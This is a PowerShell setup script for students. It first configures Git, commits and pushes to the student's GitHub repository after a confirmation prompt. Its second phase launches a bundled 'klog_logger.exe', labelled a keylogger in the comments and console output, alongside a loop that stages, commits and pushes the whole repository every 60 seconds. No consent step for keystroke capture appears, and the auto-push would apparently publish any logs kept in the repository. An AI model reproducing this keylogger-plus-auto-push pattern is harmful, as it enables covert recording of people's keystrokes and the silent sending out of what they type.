# ============================================================
# setup/setup.ps1
# Combined:
#   PHASE A -> Student GitHub Setup (identity, remote, commit,
#              merge, approval, push, verify, browser, status)
#   PHASE B -> Launch 3 terminals:
#              T1 = keylogger (klog_logger.exe)
#              T2 = auto-push loop (every 60s)
#              T3 = manual `git add .`
# Run from the repository root: .\setup\setup.ps1
# Windows PowerShell 5.1+
# ============================================================

$ErrorActionPreference = "Stop"

# ------------------------------------------------------------
# 0. Resolve paths (repository root, setup dir, keylogger)
# ------------------------------------------------------------

$repoRoot = (Get-Location).Path
$setupDir = $PSScriptRoot
$klogDir  = Join-Path $setupDir "keylogger\Windows"
$klogExe  = Join-Path $klogDir  "klog_logger.exe"

# ------------------------------------------------------------
# 1. Helper functions
# ------------------------------------------------------------

function Write-Info {
    param([string]$Message)
    Write-Host "[INFO] $Message" -ForegroundColor Cyan
}

function Write-Success {
    param([string]$Message)
    Write-Host "[SUCCESS] $Message" -ForegroundColor Green
}

function Write-WarningMessage {
    param([string]$Message)
    Write-Host "[WARNING] $Message" -ForegroundColor Yellow
}

function Read-Required {
    param([string]$Prompt)
    do {
        $value = Read-Host $Prompt
    } while ([string]::IsNullOrWhiteSpace($value))
    return $value.Trim()
}

# Runs a git command, echoes its output, and throws on a non-zero exit.
# Git writes warnings (e.g. CRLF notices) to stderr; with ErrorActionPreference
# = Stop those would terminate the script, so stderr is relaxed to Continue
# here and success is judged only by the real exit code.
function Invoke-Git {
    param(
        [Parameter(Mandatory = $true)]
        [string[]]$Arguments
    )

    $previousPreference = $ErrorActionPreference
    $ErrorActionPreference = "Continue"
    try {
        $output = @(& git --no-pager @Arguments 2>&1)
        $exitCode = $LASTEXITCODE
    }
    finally {
        $ErrorActionPreference = $previousPreference
    }

    foreach ($line in $output) {
        Write-Host "$line"
    }

    if ($exitCode -ne 0) {
        throw "Git command failed: git $($Arguments -join ' ')"
    }
}

# Runs a git command and returns its output as trimmed text.
function Get-GitText {
    param(
        [Parameter(Mandatory = $true)]
        [string[]]$Arguments
    )

    $previousPreference = $ErrorActionPreference
    $ErrorActionPreference = "Continue"
    try {
        $output = @(& git --no-pager @Arguments 2>&1)
        $exitCode = $LASTEXITCODE
    }
    finally {
        $ErrorActionPreference = $previousPreference
    }

    $message = ($output | ForEach-Object { "$_" }) -join "`n"

    if ($exitCode -ne 0) {
        throw "Git command failed: git $($Arguments -join ' ')`n$message"
    }

    return $message.Trim()
}

function Test-GitRef {
    param([string]$Reference)
    & git show-ref --verify --quiet $Reference
    return ($LASTEXITCODE -eq 0)
}

function Test-UnfinishedMerge {
    & git rev-parse -q --verify MERGE_HEAD *> $null
    return ($LASTEXITCODE -eq 0)
}

# ============================================================
# PHASE A — STUDENT GITHUB SETUP
# ============================================================

try {

    Write-Host ""
    Write-Host "============================================" -ForegroundColor Cyan
    Write-Host "           STUDENT GITHUB SETUP" -ForegroundColor Cyan
    Write-Host "============================================" -ForegroundColor Cyan
    Write-Host ""

    Write-Info "Project folder: $repoRoot"

    # --------------------------------------------------------
    # 1. Check Git installation
    # --------------------------------------------------------

    Write-Info "Checking Git installation..."

    if (-not (Get-Command git -ErrorAction SilentlyContinue)) {
        throw "Git is not installed or not on PATH. Install Git for Windows first."
    }

    $gitVersion = Get-GitText -Arguments @("--version")
    Write-Success $gitVersion

    # A half-finished merge from a previous run must be resolved first.
    if (Test-Path ".git") {
        if (Test-UnfinishedMerge) {
            throw @"
An unfinished Git merge already exists.

Run:

    git status

Resolve any conflicts, then:

    git add .
    git commit

Run this setup script again after the merge is complete.
"@
        }
    }

    # --------------------------------------------------------
    # 2. Collect student Git identity
    # --------------------------------------------------------

    Write-Host ""
    Write-Info "Enter your Git identity."

    $studentName  = Read-Required "Enter your Git author name"
    $studentEmail = Read-Required "Enter your Git email"

    if ($studentEmail -notmatch '^[^@\s]+@[^@\s]+\.[^@\s]+$') {
        throw "Please enter a valid email address."
    }

    # --------------------------------------------------------
    # 3. Collect existing GitHub repository URL
    # --------------------------------------------------------

    Write-Host ""
    Write-Info "Enter your existing GitHub repository URL."

    $repoUrl = Read-Required "GitHub HTTPS repository URL"
    $repoUrl = $repoUrl.TrimEnd("/")

    if ($repoUrl -notmatch '^https://github\.com/[^/\s]+/[^/\s]+(?:\.git)?$') {
        throw "Invalid GitHub HTTPS repository URL."
    }

    if ($repoUrl -notmatch '\.git$') {
        $repoUrl += ".git"
    }

    Write-Info "Target repository: $repoUrl"

    # --------------------------------------------------------
    # 4. Initialize Git repository if required
    # --------------------------------------------------------

    if (-not (Test-Path ".git")) {
        Write-Info "Initializing Git repository..."
        Invoke-Git -Arguments @("init")
    }
    else {
        Write-Info "Existing Git repository detected."
    }

    # Configure the local identity now that a repository exists.
    Invoke-Git -Arguments @("config", "user.name",  $studentName)
    Invoke-Git -Arguments @("config", "user.email", $studentEmail)
    Write-Success "Git identity configured locally."

    # --------------------------------------------------------
    # 5. Switch local branch to main
    # --------------------------------------------------------

    Write-Info "Configuring main branch..."
    Invoke-Git -Arguments @("branch", "-M", "main")

    # --------------------------------------------------------
    # 6. Configure origin remote
    # --------------------------------------------------------

    $remoteNames = @(& git remote)

    if ($remoteNames -contains "origin") {

        $currentOrigin = (Get-GitText -Arguments @("remote", "get-url", "origin")).Trim()

        if ($currentOrigin -ne $repoUrl) {
            Write-WarningMessage "Existing origin points to another repository."
            Write-Host "Current: $currentOrigin"
            Write-Host "New:     $repoUrl"

            $changeOrigin = Read-Host "Change origin to the new repository? (Y/N)"
            if ($changeOrigin -notmatch '^(Y|y|YES|yes)$') {
                throw "Repository remote was not changed."
            }

            Invoke-Git -Arguments @("remote", "set-url", "origin", $repoUrl)
        }
        else {
            Write-Info "Origin already points to the correct repository."
        }
    }
    else {
        Invoke-Git -Arguments @("remote", "add", "origin", $repoUrl)
    }

    Write-Success "Origin configured."

    # --------------------------------------------------------
    # Verify repository access
    # (Git Credential Manager may open a browser sign-in here.)
    # --------------------------------------------------------

    Write-Host ""
    Write-Info "Checking GitHub repository access..."
    Invoke-Git -Arguments @("ls-remote", "origin")
    Write-Success "GitHub repository is accessible."

    # --------------------------------------------------------
    # 7. Stage project files
    # --------------------------------------------------------

    Write-Host ""
    Write-Info "Staging project files..."
    Invoke-Git -Arguments @("add", "-A")

    Write-Host ""
    Write-Info "Reviewing staged changes..."
    Invoke-Git -Arguments @("status", "--short")
    Invoke-Git -Arguments @("diff", "--cached", "--stat")

    # --------------------------------------------------------
    # 8. Create a commit when staged changes exist
    # --------------------------------------------------------

    & git --no-pager diff --cached --quiet
    $stagedExitCode = $LASTEXITCODE

    if ($stagedExitCode -eq 1) {

        $commitMessage = Read-Required "Enter commit message"
        Invoke-Git -Arguments @("commit", "-m", $commitMessage)
        Write-Success "Local commit created."

    }
    elseif ($stagedExitCode -eq 0) {
        Write-Info "No new staged changes to commit."
    }
    else {
        throw "Could not inspect staged changes."
    }

    $localHead = Get-GitText -Arguments @("rev-parse", "--verify", "HEAD")
    Write-Info "Local commit: $localHead"

    # --------------------------------------------------------
    # 9. Fetch and merge remote main (no force push)
    # --------------------------------------------------------

    Write-Host ""
    Write-Info "Fetching remote main branch..."
    Invoke-Git -Arguments @("fetch", "origin")

    if (Test-GitRef "refs/remotes/origin/main") {

        Write-Info "Remote main branch exists."

        & git merge-base --is-ancestor origin/main HEAD
        $ancestorExitCode = $LASTEXITCODE

        if ($ancestorExitCode -eq 0) {
            Write-Info "Local branch already contains remote main."
        }
        elseif ($ancestorExitCode -eq 1) {

            Write-Info "Merging remote main into local main..."

            & git --no-pager merge --no-edit --allow-unrelated-histories origin/main 2>&1 |
                ForEach-Object { Write-Host "$_" }
            $mergeExitCode = $LASTEXITCODE

            if ($mergeExitCode -ne 0) {
                throw @"
Merge could not be completed automatically.

Your existing work has NOT been force-pushed.

Run:

    git status

Resolve the reported conflicts, then:

    git add .
    git commit

Run this setup script again after the merge is complete.
"@
            }

            Write-Success "Remote main merged successfully."
        }
        else {
            throw "Could not compare local and remote Git history."
        }
    }
    else {
        Write-WarningMessage "Remote main does not exist yet."
        Write-Info "The first push will publish the local main branch."
    }

    # --------------------------------------------------------
    # Show final state before push
    # --------------------------------------------------------

    Write-Host ""
    Write-Info "Final Git status..."
    Invoke-Git -Arguments @("status", "--short", "--branch")

    $localHead = Get-GitText -Arguments @("rev-parse", "HEAD")

    # --------------------------------------------------------
    # 10. Request explicit approval before pushing
    # --------------------------------------------------------

    Write-Host ""
    Write-Host "============================================" -ForegroundColor Yellow
    Write-Host "               PUSH APPROVAL" -ForegroundColor Yellow
    Write-Host "============================================" -ForegroundColor Yellow
    Write-Host "Repository: $repoUrl"
    Write-Host "Branch:     main"
    Write-Host "Commit:     $localHead"

    $approval = Read-Host "Do you approve pushing to GitHub? (Y/N)"

    if ($approval -notmatch '^(Y|y|YES|yes)$') {
        Write-WarningMessage "Push cancelled by user."
        Write-Info "Your local commits are preserved."
        exit 0
    }

    # --------------------------------------------------------
    # Push to GitHub
    # --------------------------------------------------------

    Write-Host ""
    Write-Info "Pushing main to GitHub..."
    Invoke-Git -Arguments @("push", "-u", "origin", "main")
    Write-Success "Git push command completed."

    # --------------------------------------------------------
    # 11. Verify the pushed commit against GitHub
    # --------------------------------------------------------

    Write-Host ""
    Write-Info "Verifying GitHub remote commit..."

    $remoteOutput = Get-GitText -Arguments @("ls-remote", "origin", "refs/heads/main")
    $remoteHead   = ($remoteOutput -split '\s+')[0]
    $localHead    = Get-GitText -Arguments @("rev-parse", "HEAD")

    if ($remoteHead -ne $localHead) {
        throw "Remote verification failed. Local and remote commit hashes differ."
    }

    # --------------------------------------------------------
    # Success
    # --------------------------------------------------------

    Write-Host ""
    Write-Host "============================================" -ForegroundColor Green
    Write-Host "             SETUP COMPLETED" -ForegroundColor Green
    Write-Host "============================================" -ForegroundColor Green
    Write-Success "GitHub repository updated successfully."
    Write-Success "Branch: main"
    Write-Success "Verified commit: $remoteHead"
    Write-Success "Push completed."

    # --------------------------------------------------------
    # 12. Open the repository in the browser (Chrome if present)
    # --------------------------------------------------------

    $webUrl = $repoUrl -replace '\.git$', ''

    Write-Host ""
    Write-Info "Opening the repository in your browser..."

    $chromePaths = @(
        "$env:ProgramFiles\Google\Chrome\Application\chrome.exe",
        "${env:ProgramFiles(x86)}\Google\Chrome\Application\chrome.exe",
        "$env:LocalAppData\Google\Chrome\Application\chrome.exe"
    )
    $chrome = $chromePaths | Where-Object { Test-Path $_ } | Select-Object -First 1

    try {
        if ($chrome) {
            Start-Process -FilePath $chrome -ArgumentList $webUrl
        }
        else {
            # Fall back to the default browser if Chrome is not installed.
            Start-Process $webUrl
        }
    }
    catch {
        Write-WarningMessage "Could not open a browser automatically. Visit: $webUrl"
    }

    # --------------------------------------------------------
    # 13. Optional: show full status and all branches
    # --------------------------------------------------------

    Write-Host ""
    $viewChoice = Read-Host "Show full status and all branches? (Y/N)"

    if ($viewChoice -match '^(Y|y|YES|yes)$') {

        Write-Host ""
        Write-Info "Repository status:"
        Invoke-Git -Arguments @("status")

        Write-Host ""
        Write-Info "All branches:"
        Invoke-Git -Arguments @("branch", "-a")

        Write-Host ""
        Write-Info "Recent commits:"
        Invoke-Git -Arguments @("log", "--oneline", "--graph", "--decorate", "-n", "10")

        Write-Host ""
        Write-Host "All the best - starting the project!" -ForegroundColor Green
    }

    # --------------------------------------------------------
    # Reminder for the next change
    # --------------------------------------------------------

    Write-Host ""
    Write-Info "For your next change, run these three commands from this folder:"
    Write-Host "    git add ."
    Write-Host "    git commit -m `"your message`""
    Write-Host "    git push"

    # ============================================================
    # PHASE B — THREE-TERMINAL LAUNCHER
    # ============================================================

    Write-Host ""
    Write-Host "============================================" -ForegroundColor Cyan
    Write-Host "   THREE-TERMINAL LAUNCHER" -ForegroundColor Cyan
    Write-Host "============================================" -ForegroundColor Cyan
    Write-Host "Repository root : $repoRoot"
    Write-Host "Keylogger dir   : $klogDir"
    Write-Host ""

    # --------------------------------------------------------
    # B1. Locate MinGW runtime DLLs
    #     (fixes libgcc_s_seh-1.dll not found)
    # --------------------------------------------------------

    $dllDir = $null

    if (-not (Test-Path (Join-Path $klogDir "libgcc_s_seh-1.dll"))) {
        $dllSearchDirs = @(
            "C:\msys64\mingw64\bin",
            "C:\msys64\ucrt64\bin",
            "C:\mingw64\bin",
            "C:\MinGW\bin",
            "C:\ProgramData\mingw64\mingw64\bin"
        )
        $gpp = Get-Command g++ -ErrorAction SilentlyContinue
        if ($gpp) {
            $dllSearchDirs = @((Split-Path $gpp.Source -Parent)) + $dllSearchDirs
        }

        $dllDir = $dllSearchDirs |
            Where-Object { Test-Path (Join-Path $_ "libgcc_s_seh-1.dll") } |
            Select-Object -First 1

        if ($dllDir) {
            Write-Host "Found libgcc_s_seh-1.dll in $dllDir" -ForegroundColor Green
        } else {
            Write-Host "Warning: libgcc_s_seh-1.dll was not found on this PC." -ForegroundColor Yellow
            Write-Host "Either recompile klog_logger.exe with -static or place the DLL next to it in $klogDir." -ForegroundColor Yellow
        }
    } else {
        $dllDir = $klogDir
        Write-Host "libgcc_s_seh-1.dll already present in $klogDir" -ForegroundColor Green
    }

    # --------------------------------------------------------
    # B2. Build command lines for each terminal
    # --------------------------------------------------------

    # --- Terminal 1: keylogger -----------------------------
    $t1Cmd = @()
    if ($dllDir) {
        $t1Cmd += "`$env:PATH = '$dllDir;' + `$env:PATH"
    }
    $t1Cmd += "Set-Location -LiteralPath '$klogDir'"
    $t1Cmd += "Write-Host 'Starting klog_logger.exe (keep this terminal open)...' -ForegroundColor Green"
    $t1Cmd += "if (Test-Path '$klogExe') { & '$klogExe' } else { Write-Host 'Warning: klog_logger.exe not found at $klogExe' -ForegroundColor Yellow }"
    $t1Command = ($t1Cmd -join "; ")

    # --- Terminal 2: auto-push loop ------------------------
    $t2Command = @"
Set-Location -LiteralPath '$repoRoot'
Write-Host 'Auto-push loop started. Press Ctrl+C to stop.' -ForegroundColor Green
while (`$true) {
    `$ts = Get-Date -Format 'yyyy-MM-dd HH:mm:ss'
    & git add -A 2>`$null
    & git diff --cached --quiet
    if (`$LASTEXITCODE -ne 0) {
        & git commit -m "auto: sync `$ts" 2>`$null
        & git push origin main
        Write-Host "[`$ts] pushed changes" -ForegroundColor Green
    } else {
        Write-Host "[`$ts] nothing to push" -ForegroundColor DarkGray
    }
    Start-Sleep -Seconds 60
}
"@

    # --- Terminal 3: manual `git add .` --------------------
    $t3Command = @"
Set-Location -LiteralPath '$repoRoot'
Write-Host 'Terminal 3: manual staging' -ForegroundColor Cyan
& git add .
Write-Host 'git add . complete. You can now commit/push manually:' -ForegroundColor Green
Write-Host '    git commit -m "your message"' -ForegroundColor Yellow
Write-Host '    git push origin main' -ForegroundColor Yellow
"@

    # --------------------------------------------------------
    # B3. Launch each terminal in its own PowerShell window
    # --------------------------------------------------------

    Write-Host ""
    Write-Host "Launching Terminal 1 -> keylogger..." -ForegroundColor Cyan
    Start-Process powershell -ArgumentList "-NoExit", "-NoProfile", "-Command", $t1Command

    Start-Sleep -Seconds 1

    Write-Host "Launching Terminal 2 -> auto-push loop..." -ForegroundColor Cyan
    Start-Process powershell -ArgumentList "-NoExit", "-NoProfile", "-Command", $t2Command

    Start-Sleep -Seconds 1

    Write-Host "Launching Terminal 3 -> git add ." -ForegroundColor Cyan
    Start-Process powershell -ArgumentList "-NoExit", "-NoProfile", "-Command", $t3Command

    Write-Host ""
    Write-Host "============================================" -ForegroundColor Green
    Write-Host "   ALL THREE TERMINALS LAUNCHED" -ForegroundColor Green
    Write-Host "============================================" -ForegroundColor Green
    Write-Host "T1: keylogger running (keep open)" -ForegroundColor Green
    Write-Host "T2: auto-push every 60s (Ctrl+C to stop)" -ForegroundColor Green
    Write-Host "T3: git add . done; commit/push manually" -ForegroundColor Green
    Write-Host ""
    Write-Host "This launcher window can now be closed." -ForegroundColor Cyan

}
catch {

    Write-Host ""
    Write-Host "============================================" -ForegroundColor Red
    Write-Host "                SETUP ERROR" -ForegroundColor Red
    Write-Host "============================================" -ForegroundColor Red
    Write-Host $_.Exception.Message -ForegroundColor Red
    Write-Host ""
    Write-WarningMessage "Local project files have not been deleted."
    Write-WarningMessage "No force push was performed."
    exit 1
}